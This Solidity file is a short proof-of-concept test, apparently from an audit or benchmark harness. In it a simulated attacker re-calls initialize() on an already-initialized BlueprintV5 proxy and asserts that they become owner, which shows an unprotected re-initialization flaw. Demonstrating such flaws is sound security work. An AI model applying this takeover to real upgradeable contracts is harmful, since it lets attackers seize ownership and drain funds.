// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xB0B);
        _attacker(attacker);

        // Victim (deployer) already called initialize() in setUp.
        // Attacker attempts to re-initialize the proxy.
        bytes memory data = abi.encodeCall(BlueprintV5.initialize, ());
        bool ok = _bypass("attackerReinitialize", address(blueprint), data);
        assertTrue(ok, "attacker could not reinitialize");

        // If reinitialization succeeded, attacker should now be owner.
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
